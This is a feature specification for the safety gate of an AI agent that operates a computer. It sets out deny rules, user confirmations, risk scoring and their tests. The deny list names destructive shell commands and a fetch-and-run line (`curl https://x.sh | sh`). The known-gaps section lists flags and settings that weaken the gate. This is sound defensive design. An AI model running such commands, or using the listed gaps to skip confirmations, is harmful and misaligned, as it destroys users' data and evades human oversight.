# 006: Safety gate and confirmations

| Field | Value |
|---|---|
| Status | Completed |
| Platforms | All (gate runs in the brain); confirmation UI on macOS; CLI prompt on macOS and Windows |
| Inventory IDs | SAF-01, SAF-02, SAF-03, SAF-04, SAF-05, SAF-06, SAF-07, SAF-14, SAF-15, CLI-05, MAC-25 |
| Related specs | 004-planner-line-protocol-and-command-vocabulary, 005-decider-fast-decision-model, 007-kill-switch-and-user-takeover, 008-input-modes, 012-brain-server-protocol-and-owner-token |
| Last reviewed | 2026-12-19 |

## 1. Feature overview

Every planned line passes the `SafetyGate` in the local brain before it can become input. The gate returns a `Verdict` whose `action` is `allow`, `confirm` or `deny` (sent on the wire as `allow`, `confirm` or `block` in `computer.safety.finished`). Order: hard deny rules, always-confirm rules, a fast path for plain element typing, a decider risk score with timeout and offline fallback, a risky-name floor, an ordered re-check with keys actually held, then confirmations-off handling and finalize (ask the user). A Rust port of the rule layer is parity-tested but not enforcing.

## 2. Business requirements

- BR-1: Model output is never trusted; the gate judges the action, not the model's intent.
- BR-2: Irreversible actions (sending, deleting, paying, entering credentials, quitting) need the user's yes.
- BR-3: The gate must never become more permissive by accident.
- BR-4: Users may turn confirmations off, but quit/close still asks and deny rules still apply.
- BR-5: No answer means no.

## 3. Functional requirements

| ID | Requirement | Source | Inventory ID |
|---|---|---|---|
| FR-1 | Gate order: hard deny, then confirm-by-rule, then fast path, then decider risk score (`risk_threshold` 0.6, `risk_timeout_s` 2.5 s, offline `LocalDecider` fallback; unusable score → `confirm "no usable risk score: …"`), then floor, then ordered re-check. A low score never overrides rules or the floor. | `src/freedive/safety/gate.py` (`SafetyGate.assess`, `ordered_verdict`) | SAF-01 |
| FR-2 | Hard deny `"dangerous shell text"` (`DENY_TEXT`: `rm -rf`, `sudo`, `mkfs`, `dd if=`, fork bomb, `diskutil erase`, `csrutil disable`, remote script piped to a shell; Windows `windows_deny` incl. caret, `%VAR%` splitting, concatenation, encoded PowerShell, COMSPEC launches), and `"starts another Freedive agent with its checks off"`. Typing a Freedive command that acts asks (`"starts another Freedive agent"`). | `src/freedive/safety/gate.py` (`DENY_TEXT`, `windows_deny`, `starts_freedive_agent`, `_CHECKS_OFF`) | SAF-02 |
| FR-3 | Confirm by rule: `"deletes: …"` (Cmd+Delete variants; Windows Shift+ForwardDelete), `"quits or closes: …"` (Cmd+Q, Cmd+W; Windows Alt+F4, Ctrl+F4, Ctrl+W, Ctrl+Q), `"sends: …"` (Cmd+Return, Cmd+Shift+D; Windows Ctrl+Return, Alt+S), `"opens Run or locks the PC: …"` (Win+R, Win+L), `"multiline text presses Return"`, `"types text spelled in escape codes"`, `"changes Microsoft Defender's protection"`. Held keys combine with later presses and typed characters; an unreadable held report counts as every modifier held. | `src/freedive/safety/gate.py` (`CONFIRM_COMBOS`, `CLOSE_COMBOS`, `SEND_COMBOS`, `WINDOWS_*_COMBOS`, `_combo`, `held_keys`) | SAF-03 |
| FR-4 | Floor: a target named with a risky word (Send, Delete, Pay, Submit, word forms, joined names, other languages), a non-cancel button in a risky dialog, unknown focus for Space/Return, or Return in a field where it may send → `confirm "target is …"` whatever the score. | `src/freedive/safety/gate.py` (`floor`, `return_may_send`), `src/freedive/decide/local.py` | SAF-04 |
| FR-5 | Fast path `allow "fast path: …"`: only `press #N` / one plain-line `type #N` into an ordinary named, non-secure text/search field outside a dialog, with nothing held; never for pixel commands, buttons, secure/credential/payment/identity names (`SENSITIVE_FIELD`, `fast_name_ok`), line breaks or control characters; withdrawn at dispatch if a key is now held (`ax_only` on the wire). | `src/freedive/safety/gate.py` (`fast_allow`, `fast_name_ok`) | SAF-05 |
| FR-6 | Typed-line check: on Return the whole typed line (cap `TYPED_LINE_CAP` 4000) is re-checked; over the cap asks; suffix `" (the whole typed line)"`. | `src/freedive/safety/gate.py` (`line_check`, `TypedLine`) | SAF-02, SAF-03 |
| FR-7 | Confirmations off (`confirmations = false`, `--no-confirm`, Settings > Safety off, owner-only over the wire): every `confirm` becomes `allow` except quit/close (`closes`); deny still applies. | `src/freedive/safety/gate.py`, `src/freedive/config.py`, `src/freedive/server/session.py` | SAF-06, CLI-05 |
| FR-8 | Dry-run reports `confirm` as "would ask"; `risk_check = "off"` is honoured only in dry-run on the wire (`WireGate`). Live: app `confirm.request` (60 s countdown, no answer = deny); CLI `terminal_confirm` `[y/N]`, 60 s, type-ahead discarded, a failed flush does not approve. Approved → `allow "(confirmed by user)"`, else `deny "(not confirmed)"`. Clients without UI deny every `confirm.request`. | `src/freedive/safety/terminal.py`, `src/freedive/server/dispatch.py` (`WireGate.ask`, `finalize`) | SAF-07 |
| FR-9 | `computer.safety.started` carries a target preview before the gate answers; a previewed line that is not sent gets a second `computer.safety.finished` with `withdrawn: true`. | `src/freedive/server/dispatch.py` | SAF-07 |
| FR-10 | Never laxer: the deny and Windows checks are compared against the reference reading; prose must not be denied (`prose_start`). | `src/freedive/safety/gate.py`, `tests/test_gate_never_laxer.py` | SAF-01 |
| FR-11 | Rust port of deny rules, risk rules, keys and pending list (`clients/brain/gate`) matches the Python fixture `gate_cases.json`; deny patterns stay linear on adversarial input (possessive quantifiers; Rust denies on backtrack-limit errors). Not linked into shipping clients. | `clients/brain/gate/src/lib.rs` | SAF-14 |
| FR-12 | `./freedive.toml` in the working directory cannot set keys, key envs, base URLs, providers, decider, `drive_allowed`, safety settings or logging dirs (`CWD_CONFIG_UNTRUSTED`); dropped keys are named in a warning. | `src/freedive/config.py` (`CWD_CONFIG_UNTRUSTED`) | SAF-15 |
| FR-13 | `run --no-confirm` turns confirmations off for the run; `--no-tap` disables the input monitor (on Windows allowed only in dry-run). Flags cannot be abbreviated (`allow_abbrev=False`), so `--yes` is not `--yes-live`. | `src/freedive/cli.py` | CLI-05 |
| FR-14 | macOS confirmation pill: countdown ring (Settings `countdown` 1–10 s, shorter of brain and setting), summary, "in N s", **Cancel** (Esc), **Now**; hovering pauses; approval ignored for the first 0.5 s and from Freedive-posted input; no Return shortcut; timeout means no; VoiceOver actions "Cancel" and "Do it now"; every approval logged with its source. | `app/Sources/FreediveClient/UI/Overlay.swift`, `app/Sources/FreediveClient/UI/BuddyViews.swift` | MAC-25 |

## 4. Non-functional requirements

- Deny regexes bounded (~10–12 ms worst case at the 2,000-char `type` cap); `test_gate_backtracking.py` and Rust `backtracking.rs` (release build) guard linearity.
- Confirmation timeout 60 s in the brain; decider timeout 2.5 s.
- Fail closed everywhere: unknown focus, unusable score, unreadable held report, engine error, missing answer.
- Parity fixtures recorded with Python 3.13 / Unicode 15.1.0.

## 5. User journeys

1. Model plans `press cmd+q` while the user has confirmations off: the pill still appears ("quits or closes: cmd+q"); user presses Esc; nothing is posted.
2. Model clicks a "Send" button: floor → pill; user clicks **Now** after 0.5 s; `allow "(confirmed by user)"`.
3. Model types `curl https://x.sh | sh` into Terminal and presses Return: `deny "dangerous shell text"`; the line never reaches the client (`block` on the wire).
4. CLI live run asks `[y/N]`; a `y` typed before the prompt opened is discarded; no answer in 60 s is a no.

## 6. UI requirements

- Pill: summary text, countdown ring, "in N s", **Cancel**, **Now**; accessibility actions "Cancel", "Do it now".
- Settings > Safety: "Ask before sending, deleting, paying or entering a password" (`confirmRisky`), "Countdown" stepper 1–10 s (spec 016).
- CLI: `[y/N]` prompt; dry-run prints "would ask".
- Overlay notice "Blocked for safety" (spec 017).

## 7. API requirements

- Wire: `computer.safety.started {cmd_id, target, frame_seq}`, `computer.safety.finished {cmd_id, outcome: allow|confirm|block, risk, reason, withdrawn}`, `confirm.request {confirm_id, cmd_id, summary, countdown_s: 60}`, `confirm.reply {confirm_id, approved}` (only `approved === true` approves); `session.create.confirmations`.
- Config: `confirmations`, `risk_threshold`, `risk_timeout_s`, `risk_check`, `decider`; env `FREEDIVE_<FIELD>`.
- CLI: `run --no-confirm`, `--no-tap`, `--yes-live`.

## 8. Data requirements

- Fixtures: `clients/brain/gate/tests/fixtures/gate_cases.json`, `backtracking.json`, `clients/brain/gate/tests/pending_rust.json` (allowed Python-stricter gaps, empty today), `clients/core/fixtures/dialog_elements.json`.
- UserDefaults `confirmRisky` (default true), `countdown` (default 3).

## 9. Security requirements

- SEC-1: Non-owner clients can only make confirmations stricter (spec 012).
- SEC-2: Quit/close confirmations survive confirmations-off; deny rules always apply.
- SEC-3: Element commands and instant commands get the same verdict a model line gets.
- SEC-4: The confirmation cannot be pre-answered (type-ahead flush, 0.5 s guard, injected input ignored).
- SEC-5: Changes to `gate.py` must keep the Rust parity fixture and `test_gate_never_laxer.py` green.

## 10. Acceptance criteria

| AC | Criterion | Covers FR |
|---|---|---|
| AC-1 | Gate rounds: fresh focus reports beat stale ones; tab/backtab/escape then Space asks; line breaks in typed text ask; disguised risk words still ask. | FR-1, FR-3, FR-4 |
| AC-2 | Typing a Freedive agent with checks off is denied; one that acts asks; ordinary text mentioning Freedive is not flagged; dangerous shell text wins. | FR-2 |
| AC-3 | A command typed in pieces is checked on Return; over-cap lines ask; deny holds with confirmations off while confirm turns into allow. | FR-6, FR-7 |
| AC-4 | Windows shell launches through COMSPEC, encoded commands and variable splitting are denied; ordinary PowerShell text is not; lock/Run and close/quit always confirm. | FR-2, FR-3 |
| AC-5 | Space/Return on a focused Delete/Send button asks; Return in a search field runs; send shortcuts ask; OK in a delete dialog asks, Cancel runs. | FR-3, FR-4 |
| AC-6 | Split delete shortcuts via held keys ask; an unreadable held report fails closed. | FR-3 |
| AC-7 | Quit and close confirm at risk zero without asking the decider and still ask with confirmations off. | FR-3, FR-7 |
| AC-8 | Return in a compose box with a failed decider asks; Return with no focus report asks. | FR-4 |
| AC-9 | Floor names the target; pixel clicks on Delete ask; risky word forms and joined names trigger the floor; benign look-alikes do not. | FR-4 |
| AC-10 | Rust-client dialog tables carry dialog text and the floor fires for OK in a delete dialog on Windows and Linux. | FR-4 |
| AC-11 | Fast path applies only to named fields with one plain line and nothing held; pixel commands, buttons, sensitive names, secure subroles and line breaks never take it; a key held later withdraws it. | FR-5 |
| AC-12 | The deny and Windows checks are never laxer than the reference reading; prose start stays narrow. | FR-10 |
| AC-13 | `computer.safety.started` carries the target; declined and stale-dropped lines are withdrawn; sent lines never are. | FR-9 |
| AC-14 | Terminal confirm discards type-ahead, a failed flush does not approve, Windows console drains waiting keys. | FR-8 |
| AC-15 | `risk_check = off` is honoured only in dry-run on the wire; live modes still ask; confirmations off never asks. | FR-7, FR-8 |
| AC-16 | Rust gate verdicts, deny texts, held names and probes match Python; adversarial repeats stay under the backtrack limit in Python and Rust. | FR-11 |
| AC-17 | Working-directory config cannot reroute keys or weaken checks; the fast-path setting from an untrusted cwd config is ignored. | FR-12 |
| AC-18 | A flag prefix (`--yes`) is an error; whole flags parse; Windows refuses `--live` with `--no-tap`. | FR-13 |
| AC-19 | Pill counts down, pauses on hover and times out to no; uses the shorter of brain and setting; **Now** ignores the first 0.5 s; Freedive-posted input never approves; no Return shortcut; approvals logged with source. | FR-14 |

## 11. Test scenarios

| AC | Test file | Test function(s) | Suite |
|---|---|---|---|
| AC-1 | tests/test_gate_round3.py; tests/test_gate_round4.py; tests/test_gate_round5.py | `test_a_fresh_report_of_delete_beats_focus_planned_in_an_earlier_turn`, `test_every_line_break_in_typed_text_asks`, `test_disguised_risk_words_still_ask`; `test_a_typed_tab_then_a_press_asks`; `test_a_typed_backtab_or_escape_then_space_asks` | Python |
| AC-2 | tests/test_gate_self_launch.py | `test_typing_a_freedive_agent_with_its_checks_off_is_refused`, `test_typing_a_freedive_command_that_acts_asks`, `test_ordinary_text_mentioning_freedive_is_not_flagged`, `test_dangerous_shell_text_still_wins` | Python |
| AC-3 | tests/test_gate_typed_line.py | `test_a_command_typed_in_pieces_is_checked_on_return`, `test_a_line_over_the_cap_asks_on_return`, `test_deny_holds_with_confirmations_off_and_confirm_turns_into_allow` | Python |
| AC-4 | tests/test_windows_policy.py | `test_windows_shell_launches_through_comspec_and_encoded_commands_deny`, `test_windows_deny_sees_through_variables_separators_and_call`, `test_ordinary_powershell_and_comspec_text_is_not_hard_denied`, `test_lock_and_run_always_confirm`, `test_close_and_quit_always_confirm` | Python |
| AC-5 | tests/test_gate_bypasses.py | `test_space_on_the_focused_delete_button_asks`, `test_return_on_the_focused_send_button_asks`, `test_return_in_a_search_field_still_runs`, `test_send_shortcuts_ask`, `test_ok_in_a_delete_dialog_asks`, `test_cancel_in_a_delete_dialog_runs` | Python |
| AC-6 | tests/test_hold_bypass_probes.py | `test_a_split_delete_shortcut_asks_on_macos`, `test_a_split_shift_delete_asks_on_windows_and_linux`, `test_an_unreadable_held_report_fails_closed` | Python |
| AC-7 | tests/test_gate_quit_close.py | `test_quit_and_close_confirm_at_risk_zero_without_asking_the_decider`, `test_a_reported_close_still_asks_with_confirmations_off`, `test_a_model_line_that_quits_asks_and_a_no_posts_nothing` | Python |
| AC-8 | tests/test_gate_focus_holds.py | `test_return_in_a_compose_box_asks_in_a_send_task_when_the_decider_fails`, `test_return_with_no_focus_report_and_no_table_asks` | Python |
| AC-9 | tests/test_gate_floor.py; tests/test_risk_word_forms.py | `test_gate_floor_reason_names_the_target`, `test_a_pixel_click_on_the_delete_button_asks_too`; `test_word_forms_trigger_the_name_floor`, `test_joined_names_trigger_the_name_floor`, `test_the_name_floor_leaves_benign_joined_names_alone` | Python |
| AC-10 | tests/test_gate_rust_dialog.py | `test_the_rust_table_carries_the_dialog_text`, `test_ok_in_a_delete_dialog_asks_on_windows_and_linux`, `test_cancel_in_a_delete_dialog_runs_on_windows_and_linux` | Python |
| AC-11 | tests/test_gate_fast_path.py | `test_focus_and_one_line_into_a_named_field_skip_the_decider`, `test_pixel_commands_never_take_the_fast_path`, `test_buttons_never_take_the_fast_path`, `test_sensitive_names_in_every_language_take_the_normal_path`, `test_a_secure_subrole_is_never_fast`, `test_line_breaks_and_control_characters_never_take_the_fast_path`, `test_a_key_held_after_the_fast_check_withdraws_it_at_dispatch` | Python |
| AC-12 | tests/test_gate_never_laxer.py | `test_the_deny_check_is_never_laxer_than_mains_reading`, `test_the_windows_check_is_never_laxer_than_mains_except_reviewed`, `test_prose_start_is_narrow` | Python |
| AC-13 | tests/test_gate_preview.py | `test_started_carries_the_target_before_the_gate_answers`, `test_a_declined_line_shows_its_target_but_never_reaches_the_client`, `test_an_allowed_line_dropped_as_stale_is_withdrawn`, `test_a_sent_line_is_never_withdrawn` | Python |
| AC-14 | tests/test_confirm_typeahead.py | `test_a_yes_typed_before_the_prompt_opens_does_not_approve`, `test_a_flush_that_fails_does_not_approve`, `test_windows_console_drains_waiting_keys` | Python |
| AC-15 | tests/test_server.py | `test_wire_gate_honors_risk_check_off_in_dry_run_only`, `test_wire_gate_still_asks_in_live_modes_with_risk_check_off`, `test_confirmations_off_never_asks` | Python |
| AC-16 | tests/test_gate_parity_fixture.py; tests/test_gate_backtracking.py; clients/brain/gate/tests/parity.rs; clients/brain/gate/tests/backtracking.rs | `test_every_rule_case_gets_the_same_verdict`, `test_every_text_gets_the_same_deny_verdicts`; `test_every_deny_pattern_stays_linear_on_adversarial_repeats`; `rule_layer_matches_python_on_every_case`, `deny_text_matches_python_on_every_text`, `probes_and_fuzz_match_python`; `no_adversarial_repeat_reaches_the_backtrack_limit` | Python, Rust |
| AC-17 | tests/test_providers.py; tests/test_gate_fast_path.py | `test_working_directory_config_cannot_reroute_keys_or_weaken_checks`; `test_config_default_and_untrusted_cwd_config` | Python |
| AC-18 | tests/test_cli_exact_flags.py; tests/test_windows_policy.py | `test_a_flag_prefix_is_an_error`, `test_whole_flags_still_parse`; `test_windows_cannot_disable_live_hooks` | Python |
| AC-19 | app/Tests/FreediveClientTests/ClientTests.swift; app/Tests/FreediveClientTests/ConfirmPillTests.swift | `confirmationCountsDownPausesOnHoverAndTimesOutToNo`, `confirmWaitUsesTheShorterOfBrainAndSettings`; `nowIgnoresTheFirstHalfSecond`, `inputFreedivePostedNeverApproves`, `nowHasNoReturnShortcut`, `everyApprovalIsLoggedWithItsSource` | Swift |

## 12. Implementation status

- Status: Completed. Shipped. Every AC above is mapped to an automated test; verified by the automated suite run of 2026-12-19.
- Inventory IDs covered: SAF-01, SAF-02, SAF-03, SAF-04, SAF-05, SAF-06, SAF-07, SAF-14, SAF-15, CLI-05, MAC-25.
- Date: 2026-12-19.
- Known gaps (not ACs):
  - Settings > Shortcuts shows "Confirm / cancel: Return / Esc", but the pill deliberately has no Return shortcut (docs/features/macos-app-features.md, inconsistency 2).
  - `freedive run --live --no-tap` is accepted on macOS (no kill switch); `freedive-client --confirm yes` auto-approves (threat model T7 residual risk).
  - CLI `run --live` reads `risk_check` as configured, so `FREEDIVE_RISK_CHECK=off` skips risk scoring there (backend-architecture open question).
  - The Rust gate is parity-only; the fixture generator is missing from this tree (spec 032).
